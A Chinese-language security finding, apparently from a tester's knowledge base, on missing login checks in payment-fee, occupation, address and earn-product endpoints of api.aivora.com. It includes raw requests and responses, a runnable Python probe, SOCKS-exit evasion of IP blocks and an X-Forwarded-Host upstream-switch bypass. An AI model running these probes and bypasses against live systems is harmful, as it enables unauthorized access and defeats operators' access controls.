# Aivora api.aivora.com funding-api / earn-client-api 多个 handler 自身缺登录门（匿名只读）

## 结论

`api.aivora.com` 上两个不同 upstream —— `funding-api`（路径前缀 `/funding/api/*`）与 `earn-client-api`（路径前缀 `/api/earn/*`）—— 里有多个业务 handler **自身没有挂登录门**：

- 不需要 Cookie / Token / Authorization；
- 也不需要 `Exchange-User` 之类的自报身份头；
- 只需 APK 客户端标识头（`platform: ANDROID` / `exchange-client: app` / `x-app-version: 5.6.5`）即返回 `200 + code="0"` 的真实配置。

同服务内其他 handler 的门仍在（见阴性对照），所以 `code="0"` 不是网关/兜底统一放行，而是**逐个 handler 漏加鉴权**。

## 前置条件

1. 信道二选一：
   - A) `api.aivora.com:443` 应用层可达（边缘 `Server: CW` = 华为云 CDN）；
   - B) `ws.aivora.com:443` 边缘可达，请求头带 `X-Forwarded-Host: api.aivora.com` 由前置代理选上 `earn-client-api` 上游（本条 finding#1717 用的就是这条）。
2. 零账号、零 Token、零 Cookie、零 Authorization、零 `Exchange-User`。
3. 直连出口常被边缘按客户端 IP 封（openresty `Forbid_code 020100`）→ 需要一条可用 SOCKS 出口；用 ipify 之类回显确认出口一致。
4. 本机有 TUN / fake-IP / 全局代理时必须显式 `-x socks5h://<EXIT>:<PORT>`（远端 DNS）、`socks4a`（代理侧解析域名）或 `--noproxy '*'`；python 用 `trust_env=False`，否则拿到的是代理拦截页/CDN 假响应。
5. 逐发 ≥1.8s，只做只读 GET / 空体 POST。

## 请求头基线

信道 A：

```http
Host: api.aivora.com
platform: ANDROID
exchange-client: app
x-app-version: 5.6.5
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: */*
```

信道 B（APK 客户端真实形态：边缘 vhost + 指定上游）：

```http
Host: ws.aivora.com
X-Forwarded-Host: api.aivora.com
platform: ANDROID
exchange-client: app
x-app-version: 5.6.5
exchange-language: en_us
Accept: application/json, text/plain, */*
```

POST 追加 `Content-Type: application/json`，body 用 `{}`。

## 复现

### 1) 定生死：法币支付通道费率与限额（funding-api 的 alchemyPay handler）

```http
GET /funding/api/otc/alchemyPay/order/fiatCurrency HTTP/1.1
Host: api.aivora.com
platform: ANDROID
exchange-client: app
x-app-version: 5.6.5
Accept: */*
```

实测：`HTTP 200 / 15454B / sha16=0dc34e4732dbef5f`

```json
{
  "code": "0",
  "msg": "Succeed",
  "succ": true,
  "data": "[{\"country\":\"AE\",\"country_name\":\"United Arab Emirates\",\"currency\":\"AED\",\"fee_rate\":0.034900,\"fixed_fee\":1.470000,\"id\":40035432,\"pay_max\":7345.000000,\"pay_min\":55.090000,\"pay_way_code\":\"10001\",\"pay_way_name\":\"Credit Card\"},{\"...\":\"...\",\"pay_way_name\":\"Google Pay\"}]"
}
```

> **坑**：`data` 是**字符串化 JSON**，需二次 `json.loads`。里面是逐国家/币种/支付方式的费率表（`fee_rate`、`fixed_fee`、`pay_min/pay_max`）。

### 2) 同族确认：职业字典（funding-api 的 wasabi handler）

```http
GET /funding/api/wasabi/v2/getOccupations HTTP/1.1
Host: api.aivora.com
（上述基线头，无 Cookie/Token）
```

实测：`HTTP 200 / 39197B / sha16=6b0bc0e25e56a224`，`code="0"`，`data` 为 `[{occupationCode, description}, ...]` 全量职业字典。

### 3) 同族确认：匿名生成地址（wasabi handler）

```http
GET /funding/api/wasabi/v2/address HTTP/1.1
Host: api.aivora.com
```

实测：`HTTP 200 / 80B / sha16=94fc68d8a7e6ed41`，`code="0"`，`data="978 Ivan Highway"`。

> 只观察到返回生成的地址字符串。**未验证**是否落库/写面/可被后续业务消费，不要据此推断存储型缺陷。

### 4) earn-client-api：在售理财商品参数

信道 A：

```http
GET /api/earn/product/hot HTTP/1.1
Host: api.aivora.com
（上述基线头，无 Cookie/Token）
```

实测：`HTTP 200 / 580B / sha16=73e0d97dc7b2debd`

```json
{"code":"0","msg":"Succeed","succ":true,
 "data":[{"id":"2007390399868264449","productName":"USDT","annualRate":"0.0328",
          "productType":"FLEXIBLE","status":"SUBSCRIBING",
          "icon":"https://<public-obs-bucket>.obs.ap-southeast-3.myhuaweicloud.com/earn/..."}]}
```

> 该 upstream 的 `data` 是正常 JSON 数组（不是字符串）。`icon` 指向 **UAT** 对象存储桶的路径，顺带暴露测试环境资源组织方式。

## 第二信道复测（ws 边缘 + X-Forwarded-Host，finding#1717）

同一 handler、同一份数据，换信道照样成立；说明缺陷在业务 handler，不依赖某个边缘节点。

```http
GET /api/earn/product/hot HTTP/1.1
Host: ws.aivora.com
X-Forwarded-Host: api.aivora.com
platform: ANDROID
exchange-client: app
x-app-version: 5.6.5
exchange-language: en_us
Accept: application/json, text/plain, */*
```

实测（2026-11-10 20:0x UTC+8，curl.exe 经 `socks4a://<EXIT>:4145` + `--resolve ws.aivora.com:443:<EDGE_IP>`，零 token / 零 Cookie / 零签名）：

```
HTTP/1.1 200 OK     580B
{"code":"0","msg":"success","data":[{"id":"2007390399868264449","productName":"USDT","coin":"USDT",
 "annualRate":"0.0328","productType":"FLEXIBLE","startTime":"2026-01-02T16:00:00Z",
 "endTime":"2026-01-10T15:59:59Z","status":"SUBSCRIBING","shelfStatus":"ON_SHELF",
 "icon":"https://<uat-public-obs-bucket>.obs.ap-southeast-3.myhuaweicloud.com/earn/20251229-105516.png",
 "label":"https://<uat-public-obs-bucket>.obs.ap-southeast-3.myhuaweicloud.com/earn/hot.riv"}]}
```

注意 `msg` 是 `success`（信道 A 实测为 `Succeed`），字段比信道 A 那次更全（多了 `shelfStatus` / `startTime` / `endTime` / `label`）；同一 productId、同一 `annualRate=0.0328`，可交叉印证是同一份生产/UAT 业务数据。

**该信道的阴性对照**（同出口、同头部组合、同样零凭据）：

| 请求 | 响应 | 说明 |
|---|---|---|
| `GET /api/earn/product/detail?productId=2007390399868264449` | `401 / 38B` `code 10002` | 同前缀门在位 |
| `GET /api/earn/consent/channel/enabled` | `401 / 38B` `code 10002` | 同前缀门在位 |
| `GET /api/earn/zzq<随机串>` | `401 / 38B` `code 10002` | 该前缀有统一登录过滤器，未注册路径也被兜住 |
| 带票 `exchange-token`（自控 uid）`GET /api/earn/account/summary` | `200 / 126B` code0 | 证明票/账号侧正常，排除"整前缀全挂" |
| 带票 `GET /api/earn/position/list` | `200 / 38B` code0 `[]` | 同上 |

结论链：该 upstream **有统一登录过滤器**（连随机路径都回 10002），因此 `product/hot` 的 code0 只能是**该 handler 自己漏挂鉴权**；不是 CDN 伪造，也不是网关兜底放行。

## 阴性对照（关键，写报告必带）

同一批、同一出口、同样零凭据，逐发 ≥1.8s：

| 请求 | 响应 | 说明 |
|---|---|---|
| `POST /funding/api/wasabi/v2/user/getCardCount` body `{}` | `200 / 78B / sha16=d91a2d379079ea48` `{"code":"10002","msg":"Not-logged-in"}` | **同服务内门在位** |
| `POST /api/earn/position/transaction-history` body `{}` | `401 / 38B` `code 10002` | earn-client-api 按路径组挂门（product 族缺、position 族在） |
| `GET /funding/api/zzq-rand9931` | `404 / 83B` Spring 默认回显 `{"path":"/zzq-rand9931"}` | 未注册路径基线 |
| `POST /operations/api/rpc/common/user_info/list` | `403 / 0B` | 另一 upstream 边缘/网关拒绝 |

结论链：**门在位的 handler 明确报 Not-logged-in → position 族回 401 → 未知路径回 404 Spring 默认页 → 因此 `code="0"` 是这些 handler 自身没挂登录门，而不是统一兜底或 CDN 伪造。**

## 判据

| 观测 | 含义 |
|---|---|
| `200` + `code:"0"` + `data` 为真实业务结构（费率表/字典/商品数组） | 未授权读取成立 |
| 同批 `code 10002 / Not-logged-in` 或 `401` | 同服务其他 handler 门在位 → 排除全局兜底 |
| 随机路径回 `404` Spring `{"path":"..."}`（信道 A）/ 回 `401 10002`（信道 B） | 证明后续 code0 来自真实 handler，而非网关放行 |
| 多个不同业务域（支付通道 / 职业字典 / 地址 / 理财商品）同时 code0 | 属"逐 handler 缺门"系统性缺陷，非单点疏漏 |
| 两条信道（api 直连 / ws+XFH）结果一致 | 缺陷在业务侧，不依赖边缘节点 |

## 可直接运行的探针（python3）

```python
import json, time, requests

# 信道 A：BASE = "https://api.aivora.com"（直连）
BASE = "https://api.aivora.com"
H = {
    "platform": "ANDROID",
    "exchange-client": "app",
    "x-app-version": "5.6.5",
    "Accept": "*/*",
}
PROXY = "socks5h://<SOCKS_EXIT>:4145"   # 需要 pip install requests[socks]
s = requests.Session()
s.trust_env = False
s.proxies = {"http": PROXY, "https": PROXY}
s.verify = False

CASES = [
    ("GET",  "/funding/api/otc/alchemyPay/order/fiatCurrency", None),
    ("GET",  "/funding/api/wasabi/v2/getOccupations", None),
    ("GET",  "/funding/api/wasabi/v2/address", None),
    ("GET",  "/api/earn/product/hot", None),
    # 阴性对照
    ("POST", "/funding/api/wasabi/v2/user/getCardCount", {}),
    ("POST", "/api/earn/position/transaction-history", {}),
    ("GET",  "/funding/api/zzq-rand9931", None),
]

for method, path, body in CASES:
    try:
        r = s.request(method, BASE + path, headers=H, json=body, timeout=25)
        t = r.text
        try:
            j = json.loads(t)
            code = j.get("code")
            if isinstance(j.get("data"), str):      # funding 族：data 是字符串化 JSON
                n = len(json.loads(j["data"]))
                flag = f"data(str)->{n} items"
            else:
                d = j.get("data")
                flag = f"data->{type(d).__name__}"
        except Exception:
            code, flag = "?", t[:80]
        print(f"{r.status_code:>3} {len(r.content):>6}B code={code} {method} {path}  [{flag}]")
    except Exception as e:
        print("ERR", method, path, e)
    time.sleep(1.9)
```

信道 B 的等价写法：`BASE="https://ws.aivora.com"`，`H` 里补 `Host: ws.aivora.com` / `X-Forwarded-Host: api.aivora.com` / `exchange-language: en_us`，并把 `socks4a` 出口 + `--resolve` 边缘 IP 钉死。

## 影响

- **支付成本与限额全透明**：可精确算出各币种/支付方式的通道费率、固定手续费、单笔最小/最大金额，用于推演运营成本、限额策略与套利边界。
- **理财定价泄露**：在售商品的 ID、年化（如 0.0328）、灵活/定期类型、申购起止窗口与上下架状态，可用来推算资金成本与活动排期。
- **环境信息泄露**：商品图标/标签直指 **UAT** 对象存储桶路径与素材文件名，暴露测试环境资源命名的组织方式，为后续对象存储面测绘提供线索。
- 无需注册/登录，请求与正常 App 客户端流量难以区分。

## 边界（如实记录）

- 泄露面**仅限**支付通道费率/限额配置、职业字典、生成地址字符串、在售理财商品参数；**无 PII**、**无写面**、**不能越权读他人数据**。
- 未验证 `wasabi/v2/address` 是否有服务端落库或是否可被业务消费。
- 未对 `/funding/api/*` 与 `/api/earn/*` 做全量路径枚举；本轮为定点验证。

## 关联条目（同族，不要互相替代）

- KB `aivora-benefit-bare-prefix-unauth-op-reward-config-family`（1136）：同宿主 `/benefit` upstream 的整族运营/发奖配置缺门；**本条是 /funding/api 与 /api/earn 两个另外的 upstream，端点与数据面完全不同**。
- KB `aivora-llmtrade-*`（1129/1131）、`aivora-exchange-llm-trade-v3-api-docs-unauth-openapi`（1128）：同宿主其他业务前缀，同属"逐 handler 缺门"系统性缺陷族。
- KB `bitunix-legacy-app-namespace-per-handler-missing-login-gate`（1096）、`bitunix-product-publish-private-namespace-missing-login-gate`（1103）：同类判据形态（逐 handler 缺门 + 同批阴性对照）的姊妹条目，可直接套用其报告框架。
- KB `origin-vhost-source-acl-bypass-host-xfh-upstream-switch`（1013）：信道 B 的原理条目（Host=放行站点 + X-Forwarded-Host=受限站点 选上游），本条复用了该信道。